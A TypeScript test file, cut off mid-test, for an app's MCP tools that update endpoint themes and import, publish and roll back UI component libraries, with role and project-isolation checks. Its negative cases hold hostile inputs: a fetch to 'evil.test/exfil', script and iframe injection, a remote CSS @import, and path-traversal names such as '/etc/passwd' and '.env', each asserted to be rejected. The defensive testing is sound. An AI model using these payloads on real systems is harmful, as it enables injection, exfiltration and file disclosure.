import { atomicPagePut } from './fixtures/atomic-page.js';
import assert from 'node:assert/strict';
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, relative, resolve } from 'node:path';
import { afterEach, beforeEach, describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';
import type { FastifyInstance, HTTPMethods } from 'fastify';
import { createApp } from './fixtures/authenticated-setup.js';
import { lintPageAgainstUiLibrary } from '../src/modules/ai-governance/ui-library-lint.js';

type Json = Record<string, any>;

const PASSWORD = 'Suria-Test-Pass-2026!';
const REPO_ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '../../..');
const DEMO_PACKAGE_DIR = join(REPO_ROOT, 'ui-library', 'persim-demo');

function cookieOf(res: { headers: Record<string, unknown> }, name = 'suria_v2_session'): string {
  const raw = res.headers['set-cookie'];
  const list = Array.isArray(raw) ? raw : raw ? [String(raw)] : [];
  const hit = list.find(c => String(c).startsWith(name + '='));
  return String(hit ?? '').split(';')[0] ?? '';
}

function buildSamplePackageFixture(): { manifest: Json; files: Record<string, string> } {
  const files: Record<string, string> = {
    'assets/admin.css': `:root {
  --ui-primary: #1f2937;
  --ui-nav-bg: #111827;
  --ui-header-bg: #ffffff;
  --ui-bg: #f5f6f8;
  --ui-card-bg: #ffffff;
  --ui-border: #e4e7ed;
  --ui-text: #303133;
  --ui-radius: 4px;
  --ui-control-h: 32px;
}
.ui-main { padding: var(--ui-sp-4); }
.ui-card { background: var(--ui-card-bg); border: 1px solid var(--ui-border); border-radius: var(--ui-radius); }`,
    'assets/mobile.css': `:root {
  --ui-primary: #2b3990;
  --ui-nav-bg: #ffffff;
  --ui-bg: #f4f5f7;
  --ui-card-bg: #ffffff;
  --ui-border: #ebedf0;
  --ui-text: #1f2329;
  --ui-radius: 8px;
}
.m-page { background: var(--ui-bg); color: var(--ui-text); }`,
    'assets/motion.css': `:root { --ui-ease-standard: cubic-bezier(0.2, 0, 0, 1); --ui-dur-fast: 160ms; }`,
    'assets/ui.js': 'window.UI = { open: function (id) { var el = document.getElementById(id); if (el) el.hidden = false; } };',
    'assets/icons.js': 'var UI_SVG_NS = "http://www.w3.org/2000/svg";',
    'admin/controls.html': `<html><body>
      <div class="doc-group">基础</div>
      <div class="doc-spec" data-ui="admin.filter"><div class="doc-spec-body"><form class="ui-card" data-ui="admin.filter"><input class="ui-input" /></form></div></div>
      <div class="doc-spec" data-ui="admin.table"><div class="doc-spec-body"><table class="ui-table" data-ui="admin.table"></table></div></div>
    </body></html>`,
    'admin/list.html': `<!doctype html><html><head><link rel="stylesheet" href="../assets/admin.css" /><script src="../assets/ui.js"></script></head>
      <body class="ui-page" data-scene="admin.list"><main class="ui-main"><form class="ui-card" data-ui="admin.filter"></form><table class="ui-table" data-ui="admin.table"></table></main></body></html>`,
    'admin/dashboard.html': `<!doctype html><html><head><link rel="stylesheet" href="../assets/admin.css" /></head>
      <body class="ui-page" data-scene="admin.dashboard"><main class="ui-main"><section class="ui-card"></section></main></body></html>`,
    'mobile/controls.html': `<html><body>
      <div class="doc-group">导航</div>
      <div class="doc-spec" data-ui="m.navbar"><div class="doc-spec-body"><header data-ui="m.navbar">首页</header></div></div>
    </body></html>`,
    'mobile/home.html': `<!doctype html><html><head><link rel="stylesheet" href="../assets/mobile.css" /></head>
      <body class="m-page" data-scene="m.home"><header data-ui="m.navbar">首页</header></body></html>`
  };
  const manifest: Json = {
    library: 'persim-demo-ui',
    project: '星河服务管家',
    endpoints: {
      ops: { name: '运营平台', css: 'assets/admin.css' },
      user: { name: '用户端', css: 'assets/mobile.css' }
    },
    shared: { motion: 'assets/motion.css', runtime: 'assets/ui.js', icons: 'assets/icons.js' },
    rules: ['管理后台页面不画左侧导航目录与外层壳，直接输出满宽 <main class="ui-main">'],
    glossary: { 订单号前缀: { SORD: '标准服务订单' } },
    controls: [
      { id: 'admin.filter', name: '筛选区', endpoint: 'desktop', usage: '列表筛选', source: 'admin/controls.html#admin.filter' },
      { id: 'admin.table', name: '数据表', endpoint: 'desktop', usage: '列表表格', source: 'admin/controls.html#admin.table' },
      { id: 'm.navbar', name: '导航栏', endpoint: 'mobile', usage: '顶部导航', source: 'mobile/controls.html#m.navbar' }
    ],
    scenes: [
      { id: 'admin.list', title: '全部订单', endpoint: 'ops', businessLine: '通用', file: 'admin/list.html', controls: ['admin.filter', 'admin.table'], missingControls: [] },
      { id: 'admin.dashboard', title: '工作台', endpoint: 'ops', businessLine: '通用', file: 'admin/dashboard.html', controls: [], missingControls: [] },
      { id: 'm.home', title: '首页', endpoint: 'user', businessLine: '通用', file: 'mobile/home.html', controls: ['m.navbar'], missingControls: [] }
    ]
  };
  files['library.json'] = JSON.stringify(manifest);
  return { manifest, files };
}

describe('v2.18 MCP endpoint theme & UI library write tools', () => {
  let app: FastifyInstance;
  let dir: string;
  let adminCookie: string;
  let projectId: string;
  let projectSlug: string;
  let opsEpId: string;
  let providerEpId: string;
  let userEpId: string;
  let productToken: string;
  const reviewHost = 'library.example.test';

  const api = async (method: HTTPMethods, url: string, payload?: unknown, headers: Record<string, string> = { cookie: adminCookie }) => {

    // Page HTML is atomic v2 only: a legacy page draft save is committed as a v2 revision instead.

    const atomic = atomicPagePut(app.db, method, url, payload);

    if (atomic) return atomic;
    const res = await app.inject({ method, url, payload: payload as Json, headers: { host: 'localhost', ...headers } });
    assert.ok(res.statusCode < 300, `${method} ${url} -> ${res.statusCode} ${res.body}`);
    return res.json() as Json;
  };

  const mcp = async (name: string, args: Json, authHeaders: Record<string, string> = { authorization: `Bearer ${productToken}` }) => {
    const res = await app.inject({
      method: 'POST',
      url: '/mcp',
      headers: { host: 'localhost', ...authHeaders },
      payload: { jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name, arguments: args } }
    });
    assert.equal(res.statusCode, 200, res.body);
    const r = res.json().result;
    return { error: Boolean(r.isError), data: JSON.parse(r.content[0].text) as Json };
  };

  const importDraft = async (args: Json, headers?: Record<string, string>) => {
    const preview = await mcp('import_or_update_ui_library', { ...args, dryRun: true }, headers);
    assert.equal(preview.error, false, JSON.stringify(preview.data));
    const result = await mcp('import_or_update_ui_library', { ...args, draftToken: preview.data.report.draftToken }, headers);
    assert.equal(result.error, false, JSON.stringify(result.data));
    return result;
  };
  const publish = (endpoint: string, draft: Json, note?: string) =>
    mcp('publish_ui_library', { projectId, endpoint, expectedDraftToken: draft.library.draftToken, note });

  const pairDeviceForCookie = async (cookie: string, clientName = 'Test-Mac') => {
    const startRes = await app.inject({ method: 'POST', url: '/api/device/start', headers: { host: 'localhost' }, payload: { clientName } });
    assert.equal(startRes.statusCode, 201, startRes.body);
    const { user_code, device_code } = startRes.json() as { user_code: string; device_code: string };
    const inspected = await api('POST', '/api/device/authorize', { action: 'inspect', user_code }, { cookie });
    await api('POST', '/api/device/authorize', { action: 'approve', user_code, pairId: inspected.pairId, reviewToken: inspected.reviewToken }, { cookie });
    const ex = await app.inject({ method: 'POST', url: '/api/device/exchange', headers: { host: 'localhost' }, payload: { device_code } });
    assert.equal(ex.statusCode, 200, ex.body);
    return { token: (ex.json() as { access_token: string }).access_token, keyId: inspected.pairId as string };
  };

  beforeEach(async () => {
    dir = mkdtempSync(join(tmpdir(), 'suria-v218-mcp-'));
    app = await createApp({ dbPath: join(dir, 'db.sqlite'), requireAuth: true, seedDemo: false, logger: false });
    const setupRes = await app.inject({
      method: 'POST',
      url: '/api/auth/setup',
      headers: { host: 'localhost' },
      payload: { username: 'admin', password: PASSWORD, displayName: '管理员' }
    });
    assert.equal(setupRes.statusCode, 201, setupRes.body);
    adminCookie = cookieOf(setupRes);

    const proj = await api('POST', '/api/projects', { name: '星河服务管家', slug: 'persim-demo', publicDomain: reviewHost, brandColor: '#f58212' });
    projectId = proj.id as string;
    projectSlug = proj.slug as string;

    opsEpId = (await api('POST', `/api/projects/${projectId}/endpoints`, { code: 'ops', name: '运营平台', kind: 'desktop' })).id as string;
    providerEpId = (await api('POST', `/api/projects/${projectId}/endpoints`, { code: 'provider', name: '服务商平台', kind: 'desktop' })).id as string;
    userEpId = (await api('POST', `/api/projects/${projectId}/endpoints`, { code: 'user', name: '用户端', kind: 'miniprogram' })).id as string;

    productToken = (await api('POST', `/api/projects/${projectId}/dev-tokens`, { label: 'Product MCP', track: 'product' })).token as string;
  });

  afterEach(async () => {
    await app.close();
    rmSync(dir, { recursive: true, force: true });
  });

  it('update_endpoint_theme updates brandColor, --ui-* overrides, auto-derives palette, restores auto, logs audit, and serves live CSS', async () => {
    const res = await mcp('update_endpoint_theme', {
      projectId: projectSlug,
      endpoint: 'OPS', // case-insensitive code resolution
      brandColor: '#1f2937',
      tokens: {
        '--ui-nav-bg': '#111827',
        '--ui-bg': '#f5f6f8',
        '--ui-radius': '4px',
        '--ui-fs-md': '14px',
        '--ui-sp-4': '16px'
      },
      customCss: '.gm-tag { font-weight: 600; }',
      componentNotes: '极简炭黑方案',
      note: '切换运营平台主色为方案 4 极简炭黑'
    });
    assert.equal(res.error, false, JSON.stringify(res.data));
    assert.equal(res.data.endpoint.id, opsEpId);
    assert.equal(res.data.endpoint.brandColor, '#1f2937');
    assert.equal(res.data.styleKit.tokens.primary, '#1f2937');
    assert.equal(res.data.styleKit.tokens.navBg, '#111827');
    assert.equal(res.data.styleKit.tokens.onPrimary, '#ffffff');
    assert.equal(res.data.styleKit.tokens.radius, '4px');
    assert.equal(res.data.styleKit.tokens.fontSizes.md, '14px');
    assert.equal(res.data.styleKit.tokens.spacing['4'], '16px');
    assert.ok(res.data.styleKit.manualKeys.includes('navBg'));

    // Live theme.css & style-kit & get_project_specs reflect changes immediately
    const cssRes = await app.inject({ method: 'GET', url: `/api/projects/${projectId}/endpoints/${opsEpId}/theme.css`, headers: { cookie: adminCookie } });
    assert.equal(cssRes.statusCode, 200);
    assert.match(cssRes.body, /--ui-primary: #1f2937;/);
    assert.match(cssRes.body, /--ui-nav-bg: #111827;/);
    assert.match(cssRes.body, /\.gm-tag \{ font-weight: 600; \}/);

    const specs = await mcp('get_project_specs', { projectId });
    assert.equal(specs.error, false);
    const opsKit = specs.data.endpointStyleKits.find((k: Json) => k.endpointId === opsEpId);
    assert.equal(opsKit.tokens.primary, '#1f2937');
    assert.equal(opsKit.componentNotes, '极简炭黑方案');

    // Audit log persisted with actor & note
    const audit = app.db
      .prepare("SELECT actor, payload_json FROM audit_logs WHERE project_id = ? AND action = 'endpoint.style_kit_updated' AND entity_id = ? ORDER BY created_at DESC LIMIT 1")
      .get(projectId, opsEpId) as { actor: string; payload_json: string } | undefined;
    assert.ok(audit);
    assert.match(audit.actor, /^mcp:product:/);
    assert.equal(JSON.parse(audit.payload_json).note, '切换运营平台主色为方案 4 极简炭黑');

    // Restoring navBg to auto via restoreAuto drops it from manualKeys and derives from new brandColor
    const autoRes = await mcp('update_endpoint_theme', {
      projectId,
      endpoint: opsEpId,
      brandColor: '#2563eb',
      restoreAuto: ['--ui-nav-bg'],
      note: '恢复侧栏自动派生'
    });
    assert.equal(autoRes.error, false, JSON.stringify(autoRes.data));
    assert.ok(!autoRes.data.styleKit.manualKeys.includes('navBg'));
    assert.notEqual(autoRes.data.styleKit.tokens.navBg, '#111827');

    // Invalid colors, conflicting brandColor vs tokens.primary, unknown tokens, unsafe CSS are rejected cleanly
    for (const badArgs of [
      { projectId, endpoint: 'ops', brandColor: 'red' },
      { projectId, endpoint: 'ops', brandColor: '#111111', tokens: { '--ui-primary': '#222222' } },
      { projectId, endpoint: 'ops', tokens: { '--ui-evil': '#111111' } },
      { projectId, endpoint: 'ops', tokens: { '--ui-radius': 'huge' } },
      { projectId, endpoint: 'ops', customCss: '@import url(https://evil.test/x.css);' },
      { projectId, endpoint: 'ops', customCss: '</style><script>alert(1)</script>' },
      { projectId, endpoint: 'ops', presetKey: 'unknown_preset' },
      { projectId, endpoint: 'ops', note: 'no fields' }
    ]) {
      const bad = await mcp('update_endpoint_theme', badArgs);
      assert.equal(bad.error, true, `Expected error for ${JSON.stringify(badArgs)}`);
    }
    // DB still holds #2563eb from last valid save
    const kitAfterBad = await api('GET', `/api/projects/${projectId}/style-kit`);
    assert.equal(kitAfterBad.endpoints.find((e: Json) => e.endpoint.id === opsEpId).styleKit.tokens.primary, '#2563eb');
  });

  it('import_or_update_ui_library supports incremental updates, document import, publish_ui_library versioning & rollback', async () => {
    // 1. Incremental dryRun writes nothing
    const input = {
      projectId,
      endpoint: 'provider',
      applyTokens: true,
      baseJs: 'window.SP = { ready: true };',
      name: '服务商组件库',
      baseCss: ':root { --ui-primary: #1f2937; } .sp-shell { padding: var(--ui-sp-3); }',
      rules: ['每屏一个主按钮'],
      glossary: { 师傅: '上门安装维修技师' },
      components: [
        { code: 'admin.btn', name: '按钮', category: '基础', html: '<button class="ui-btn" data-ui="admin.btn">确定</button>' }
      ],
      scene: {
        code: 'admin.work',
        name: '工作台',
        html: '<body data-ui-scene="admin.work"><div data-ui-block="main"><button class="ui-btn" data-ui="admin.btn">确定</button></div></body>',
        requiredBlocks: [{ block: 'main', name: '主区域' }],
        allowedComponents: ['admin.btn']
      }
    };
    const incDry = await mcp('import_or_update_ui_library', { ...input, dryRun: true });
    assert.equal(incDry.error, false, JSON.stringify(incDry.data));
    assert.equal(incDry.data.dryRun, true);
    assert.deepEqual(incDry.data.report.added.sort(), ['admin.btn', 'admin.work']);
    assert.equal((await api('GET', `/api/projects/${projectId}/endpoints/${providerEpId}/ui-library`)).library, null);

    // 2. Incremental write + publish v1
    const saved = await mcp('import_or_update_ui_library', { ...input, draftToken: incDry.data.report.draftToken });
    assert.equal(saved.error, false, JSON.stringify(saved.data));
    const v1Res = await publish('provider', saved.data, '首版发布');
    assert.equal(v1Res.error, false, JSON.stringify(v1Res.data));
    assert.equal(v1Res.data.published, true);
    assert.equal(v1Res.data.version, 1);
    assert.equal(v1Res.data.library.baseCss?.includes('--ui-primary'), undefined);
    // :root token applied to provider endpoint
    const styleKit = await api('GET', `/api/projects/${projectId}/style-kit`);
    assert.equal(styleKit.endpoints.find((e: Json) => e.endpoint.id === providerEpId).styleKit.tokens.primary, '#1f2937');

    // 3. Report missing component gap -> fulfill incrementally -> publish_ui_library v2 resolves gap
    const reqId = (await api('POST', `/api/projects/${projectId}/requirements`, { title: '派单', endpointId: providerEpId })).id as string;
    const pageId = (await api('POST', `/api/requirements/${reqId}/pages`, { title: '工作台', endpointId: providerEpId })).id as string;
    const gap = await mcp('report_missing_ui_component', {
      projectId,
      endpoint: 'provider',
      pageId,
      purpose: '派单弹窗',
      suggestedCode: 'admin.assign-modal'
    });
    assert.equal(gap.error, false);

    const upd = await importDraft({
      projectId,
      endpoint: 'provider',
      component: {
        code: 'admin.assign-modal',
        name: '派单弹窗',
        html: '<div class="ui-card" data-ui="admin.assign-modal">指派师傅</div>',
        fromGapId: gap.data.gapId
      },
      rules: ['每屏一个主按钮', '派单必须确认师傅档期']
    });
    assert.equal(upd.error, false, JSON.stringify(upd.data));
    assert.deepEqual(upd.data.report.added, ['admin.assign-modal']);

    const v2Pub = await publish('provider', upd.data, 'v2 补齐派单弹窗');
    assert.equal(v2Pub.error, false, JSON.stringify(v2Pub.data));
    assert.equal(v2Pub.data.version, 2);
    assert.equal(v2Pub.data.resolvedGaps, 1);

    // 4. Unchanged publish fails; rollback to v1 -> publish v3 keeps v1 & v2 history intact
    const dupPub = await publish('provider', upd.data);
    assert.equal(dupPub.error, true);

    const restored = await mcp('publish_ui_library', {
      projectId,
      endpoint: 'provider',
      restoreVersion: 1,
      expectedDraftToken: v2Pub.data.library.draftToken
    });
    assert.equal(restored.error, false, JSON.stringify(restored.data));
    assert.equal(restored.data.restoredFromVersion, 1);
    assert.equal(restored.data.published, false);
    const rollbackPub = await publish('provider', restored.data, '回滚到 v1');
    assert.equal(rollbackPub.error, false, JSON.stringify(rollbackPub.data));
    assert.equal(rollbackPub.data.version, 3);
    assert.deepEqual(rollbackPub.data.versions.map((v: Json) => v.version), [3, 2, 1]);

    const cat = await mcp('get_ui_library', { projectId, endpoint: 'provider' });
    assert.equal(cat.data.version, 3);
    assert.ok(!cat.data.components.some((c: Json) => c.code === 'admin.assign-modal'));

    // 5. Deleting a component referenced by a surviving scene is blocked; updating scene + deleteCodes succeeds
    const badDel = await mcp('import_or_update_ui_library', {
      projectId,
      endpoint: 'provider',
      dryRun: true,
      deleteCodes: ['admin.btn']
    });
    assert.equal(badDel.error, true);

    // 6. Full document import (replace) with stale draftToken protection
    const exportedV2 = await api('GET', `/api/projects/${projectId}/endpoints/${providerEpId}/ui-library/export?version=2`);
    const docDry = await mcp('import_or_update_ui_library', {
      projectId,
      endpoint: 'provider',
      document: exportedV2,
      mode: 'replace',
      dryRun: true
    });
    assert.equal(docDry.error, false);
    // Mutate draft after dryRun -> committing with stale draftToken must fail
    await importDraft({
      projectId,
      endpoint: 'provider',
      component: { code: 'admin.extra', name: '额外', html: '<div data-ui="admin.extra"></div>' }
    });
    const staleCommit = await mcp('import_or_update_ui_library', {
      projectId,
      endpoint: 'provider',
      document: exportedV2,
      mode: 'replace',
      draftToken: docDry.data.report.draftToken
    });
    assert.equal(staleCommit.error, true);

    const replace = { projectId, endpoint: 'provider', document: exportedV2, mode: 'replace' };
    const directReplace = await mcp('import_or_update_ui_library', replace);
    assert.equal(directReplace.error, true);
    assert.equal(directReplace.data.report.draftToken, undefined);
    const checkedReplace = await importDraft(replace);
    assert.ok(checkedReplace.data.report.removed.includes('admin.extra'));
    assert.equal((await publish('provider', checkedReplace.data)).data.version, 4);
  });

  it('imports & publishes a library package via MCP (including real ui-library/persim-demo when present) and applies #1f2937 theme', async () => {
    const loadPackageFiles = (dirPath: string): { manifest: Json; files: Record<string, string> } => {
      const files: Record<string, string> = {};
      const walk = (current: string) => {
        for (const entry of readdirSync(current)) {
          if (entry.startsWith('.')) continue;
          const full = join(current, entry);
          if (statSync(full).isDirectory()) walk(full);
          else if (/\.(?:html?|css|js|json)$/i.test(entry)) {
            files[relative(dirPath, full).replace(/\\/g, '/')] = readFileSync(full, 'utf8');
          }
        }
      };
      walk(dirPath);
      return { manifest: JSON.parse(files['library.json']!) as Json, files };
    };
    const hasRealPackage = existsSync(join(DEMO_PACKAGE_DIR, 'library.json'));
    const { manifest, files } = hasRealPackage ? loadPackageFiles(DEMO_PACKAGE_DIR) : buildSamplePackageFixture();

    // Import & publish 'ops' endpoint with applyTokens: true
    const opsDraft = await importDraft({
      projectId,
      endpoint: 'ops',
      manifest,
      files,
      packageEndpoint: 'ops',
      mode: 'replace',
      applyTokens: true,
      note: '导入星河服务管家运营平台模板库（含去重复侧栏 + 极简炭黑 #1f2937）'
    });
    const opsRes = await publish('ops', opsDraft.data);
    assert.equal(opsRes.error, false, JSON.stringify(opsRes.data));
    assert.equal(opsRes.data.published, true);
    assert.equal(opsRes.data.version, 1);
    assert.ok(opsRes.data.library.componentCount >= 2);
    assert.ok(opsRes.data.library.sceneCount >= 2);
    if (hasRealPackage) {
      assert.equal(opsRes.data.library.componentCount, 35);
      assert.equal(opsRes.data.library.sceneCount, 9);
    }

    // Verify endpoint theme updated to #1f2937 / #111827 immediately
    const kit = await api('GET', `/api/projects/${projectId}/style-kit`);
    const opsKit = kit.endpoints.find((e: Json) => e.endpoint.id === opsEpId);
    assert.equal(opsKit.endpoint.brandColor, '#1f2937');
    assert.equal(opsKit.styleKit.tokens.primary, '#1f2937');
    assert.equal(opsKit.styleKit.tokens.navBg, '#111827');

    // Verify published catalog & scene HTML have no duplicate ui-sidebar
    const items = await mcp('get_ui_library', { projectId, endpoint: 'ops', codes: ['admin.list', 'admin.dashboard'] });
    assert.equal(items.error, false);
    assert.equal(items.data.items.length, 2);
    for (const scene of items.data.items as Json[]) {
      assert.ok(!scene.html.includes('ui-sidebar'), `${scene.code} must not contain duplicate ui-sidebar`);
      assert.ok(scene.html.includes('<main class="ui-main">'), `${scene.code} keeps <main class="ui-main">`);
    }

    // Re-importing identical package leaves the published draft clean
    const reSync = await importDraft({
      projectId,
      endpoint: 'ops',
      manifest,
      files,
      packageEndpoint: 'ops',
      mode: 'replace',
      applyTokens: true
    });
    assert.equal(reSync.error, false, JSON.stringify(reSync.data));
    assert.equal(reSync.data.library.draftDirty, false);
    assert.equal(reSync.data.library.publishedVersion, 1);

    // Import 'user' endpoint (auto-matched by endpoint code 'user')
    const userDraft = await importDraft({
      projectId,
      endpoint: 'user',
      files,
      mode: 'replace'
    });
    const userRes = await publish('user', userDraft.data);
    assert.equal(userRes.error, false, JSON.stringify(userRes.data));
    assert.ok(userRes.data.library.componentCount >= 1);
    assert.ok(userRes.data.library.sceneCount >= 1);
    if (hasRealPackage) {
      assert.equal(userRes.data.library.componentCount, 56);
      assert.equal(userRes.data.library.sceneCount, 22);
    }

    // Prototype page built from ops admin.list renders with #1f2937 CSS & passes deviation lint
    const reqId = (await api('POST', `/api/projects/${projectId}/requirements`, { title: '全部订单', endpointId: opsEpId })).id as string;
    const pageId = (await api('POST', `/api/requirements/${reqId}/pages`, { title: '全部订单页', endpointId: opsEpId })).id as string;
    const listHtml = items.data.items.find((i: Json) => i.code === 'admin.list').html as string;
    await api('PUT', `/api/drafts/page_html/${pageId}`, { content: listHtml });
    const rendered = await app.inject({
      method: 'GET',
      url: `/api/projects/${projectId}/review-pages/${pageId}/render?draft=1`,
      headers: { cookie: adminCookie }
    });
    assert.equal(rendered.statusCode, 200);
    assert.match(rendered.body, /--ui-primary: #1f2937;/);
    assert.match(rendered.body, /<script data-ui-runtime>/);
    assert.deepEqual(lintPageAgainstUiLibrary(app.db, { endpointId: opsEpId, html: listHtml })?.issues, []);
  });

  it('rejects illegal paths, unsafe CSS/HTML/JS, and raw colors on UI library writes', async () => {
    const validManifest = {
      endpoints: { ops: { name: '运营平台', css: 'assets/admin.css' } },
      controls: [],
      scenes: [{ id: 'admin.list', title: '列表', endpoint: 'ops', file: 'admin/list.html', controls: [] }]
    };

    for (const badFiles of [
      { '../secret.css': 'x', 'assets/admin.css': '.a{display:block}', 'admin/list.html': '<body data-ui-scene="admin.list"></body>' },
      { '/etc/passwd': 'x', 'assets/admin.css': '.a{display:block}', 'admin/list.html': '<body data-ui-scene="admin.list"></body>' },
      { '.env': 'SECRET=1', 'assets/admin.css': '.a{display:block}', 'admin/list.html': '<body data-ui-scene="admin.list"></body>' },
      { 'assets/admin.css': '.a{display:block}', 'admin/list.html': '<body data-ui-scene="admin.list"></body>', 'bad\0file.html': 'x' }
    ]) {
      const res = await mcp('import_or_update_ui_library', {
        projectId,
        endpoint: 'ops',
        manifest: validManifest,
        files: badFiles,
        packageEndpoint: 'ops'
      });
      assert.equal(res.error, true, `Expected path rejection for ${Object.keys(badFiles).join(',')}`);
    }

    // Manifest pointing out of package root
    const escapeManifest = {
      ...validManifest,
      scenes: [{ id: 'admin.list', title: '列表', endpoint: 'ops', file: '../../outside.html', controls: [] }]
    };
    const escapeRes = await mcp('import_or_update_ui_library', {
      projectId,
      endpoint: 'ops',
      manifest: escapeManifest,
      files: { 'assets/admin.css': '.a{display:block}' },
      packageEndpoint: 'ops'
    });
    assert.equal(escapeRes.error, true);

    // Unsafe CSS, raw color, unsafe HTML, unsafe baseJs in incremental mode
    for (const badUpdate of [
      { baseCss: '@import url(https://evil.test/x.css);' },
      { baseCss: '.bad { color: #123456; }' },
      { baseCss: '.bad { color: var(--ui-not-in-contract); }' },
      { baseJs: 'fetch("https://evil.test/exfil");' },
      { baseJs: 'export const x = 1;' },
      { component: { code: 'admin.bad', name: 'Bad', html: '<div data-ui="admin.bad"><iframe src="https://evil.test"></iframe></div>' } },
      { component: { code: 'admin.bad', name: 'Bad', html: '<div data-ui="admin.bad" style="color:#ff0000">x</div>' } },
      { component: { code: 'admin.bad', name: 'Bad', html: '<div>missing data-ui</div>' } },
      { scene: { code: 'admin.bad', name: 'Bad', html: '<body>no scene marker</body>' } }
    ]) {
      const res = await mcp('import_or_update_ui_library', { projectId, endpoint: 'ops', dryRun: true, ...badUpdate });
      assert.equal(res.error, true, `Expected error for ${JSON.stringify(badUpdate)}`);
    }
    assert.equal((await api('GET', `/api/projects/${projectId}/endpoints/${opsEpId}/ui-library`)).library, null);
  });

  it('enforces project isolation, device pairing, workbench roles, and token scopes', async () => {
    const otherProj = await api('POST', '/api/projects', { name: '其他项目', slug: 'other-proj' });
    const otherId = otherProj.id as string;
    const otherEp = (await api('POST', `/api/projects/${otherId}/endpoints`, { code: 'ops', name: '运营', kind: 'desktop' })).id as string;

    // 1. Cross-project token & endpoint smuggling rejected
    assert.equal((await mcp('update_endpoint_theme', { projectId: otherId, endpoint: 'ops', brandColor: '#1f2937' })).error, true);
    assert.equal((await mcp('update_endpoint_theme', { projectId, endpoint: otherEp, brandColor: '#1f2937' })).error, true);
    assert.equal(
      (await mcp('import_or_update_ui_library', {
        projectId: otherId,
        endpoint: 'ops',
        component: { code: 'admin.btn', name: 'btn', html: '<button data-ui="admin.btn">x</button>' }
      })).error,
      true
    );

    // 2. Unowned fullstack / frontend / backend tokens cannot write UI config
    const feToken = (await api('POST', `/api/projects/${projectId}/dev-tokens`, { label: 'FE', track: 'frontend' })).token as string;
    const fsToken = (await api('POST', `/api/projects/${projectId}/dev-tokens`, { label: 'FS', track: 'fullstack' })).token as string;
    const feHttp = await app.inject({
      method: 'POST',
      url: '/mcp',
      headers: { host: 'localhost', authorization: `Bearer ${feToken}` },
      payload: { jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'update_endpoint_theme', arguments: { projectId, endpoint: 'ops', brandColor: '#1f2937' } } }
    });
    assert.equal(feHttp.statusCode, 401);
    assert.equal((await mcp('update_endpoint_theme', { projectId, endpoint: 'ops', brandColor: '#1f2937' }, { authorization: `Bearer ${fsToken}` })).error, true);

    // 3. Device pairing with authorized roles (designer, pm) vs unauthorized roles (dev, reviewer)
    const mkUser = async (username: string, role: string, projectIds?: string[]) => {
      const created = await api('POST', '/api/workbench-users', {
        username,
        role,
        password: PASSWORD,
        ...(projectIds ? { projectScopeMode: 'selected', projectIds } : { projectScopeMode: 'all' })
      });
      const login = await app.inject({
        method: 'POST',
        url: '/api/auth/login',
        headers: { host: 'localhost' },
        payload: { username, password: PASSWORD }
      });
      assert.equal(login.statusCode, 200);
      return { id: created.user.id as string, cookie: cookieOf(login) };
    };

    const designer = await mkUser('designer1', 'designer', [projectId]);
    const devUser = await mkUser('dev1', 'dev', [projectId]);
    const reviewerUser = await mkUser('rev1', 'reviewer', [projectId]);

    const pmUser = await mkUser('pm1', 'pm', [projectId]);
    // Only admin / pm may pair a device (v2.18): designer, dev and reviewer are refused at approval.
    for (const cookie of [designer.cookie, devUser.cookie, reviewerUser.cookie]) {
      const startRes = await app.inject({ method: 'POST', url: '/api/device/start', headers: { host: 'localhost' }, payload: { clientName: 'Refused-Mac' } });
      const { user_code } = startRes.json() as { user_code: string };
      const res = await app.inject({ method: 'POST', url: '/api/device/authorize', headers: { host: 'localhost', cookie }, payload: { action: 'inspect', user_code } });
      assert.equal(res.statusCode, 403, res.body);
    }
    const pmDevice = await pairDeviceForCookie(pmUser.cookie, 'PM-Mac');

    // dev & reviewer sessions denied
    for (const headers of [
      { cookie: devUser.cookie },
      { cookie: reviewerUser.cookie }
    ]) {
      const r1 = await mcp('update_endpoint_theme', { projectId, endpoint: 'ops', brandColor: '#1f2937' }, headers);
      assert.equal(r1.error, true);
      assert.match(r1.data.error, /有权限修改端主题/);
      const r2 = await mcp('import_or_update_ui_library', {
        projectId,
        endpoint: 'ops',
        component: { code: 'admin.x', name: 'x', html: '<div data-ui="admin.x"></div>' }
      }, headers);
      assert.equal(r2.error, true);
    }

    // PM device allowed inside projectId, denied on otherId, and immediately blocked if demoted to dev
    const okTheme = await mcp('update_endpoint_theme', { projectId, endpoint: 'ops', brandColor: '#1f2937' }, { authorization: `Bearer ${pmDevice.token}` });
    assert.equal(okTheme.error, false, JSON.stringify(okTheme.data));
    const okLib = await importDraft({
      projectId,
      endpoint: 'ops',
      component: { code: 'admin.card', name: '卡片', html: '<div class="ui-card" data-ui="admin.card"></div>' }
    }, { authorization: `Bearer ${pmDevice.token}` });
    assert.equal(okLib.error, false, JSON.stringify(okLib.data));
    const crossDevice = await mcp('update_endpoint_theme', { projectId: otherId, endpoint: 'ops', brandColor: '#1f2937' }, { authorization: `Bearer ${pmDevice.token}` });
    assert.equal(crossDevice.error, true);
    assert.match(crossDevice.data.error, /项目授权范围/);

    // Demote pm -> dev live -> next device call immediately refused
    await api('PATCH', `/api/workbench-users/${pmUser.id}`, { role: 'dev' });
    const demotedRes = await mcp('publish_ui_library', { projectId, endpoint: 'ops' }, { authorization: `Bearer ${pmDevice.token}` });
    assert.equal(demotedRes.error, true);
    assert.match(demotedRes.data.error, /有权限修改端主题/);

    // 4. Review-site member personal tokens: all member credentials are read-only at the product gateway
    const reqId = (await api('POST', `/api/projects/${projectId}/requirements`, { title: 'R1' })).id as string;
    const mkMemberToken = async (username: string, role: string, scopeType: 'project' | 'requirement') => {
      await api('POST', `/api/projects/${projectId}/members`, {
        username,
        displayName: username,
        role,
        password: PASSWORD,
        scopeType,
        ...(scopeType === 'requirement' ? { scopeIds: [reqId] } : {})
      });
      const login = await app.inject({
        method: 'POST',
        url: `/api/projects/${projectId}/review-login`,
        headers: { host: reviewHost },
        payload: { username, password: PASSWORD }
      });
      assert.equal(login.statusCode, 200);
      const memberCookie = cookieOf(login, 'suria_v2_member');
      const rot = await api('POST', `/api/projects/${projectId}/review-agent-token/rotate`, {}, { cookie: memberCookie, host: reviewHost });
      return rot.rawToken as string;
    };

    const fullPmMemberTok = await mkMemberToken('m-pm-full', 'pm', 'project');
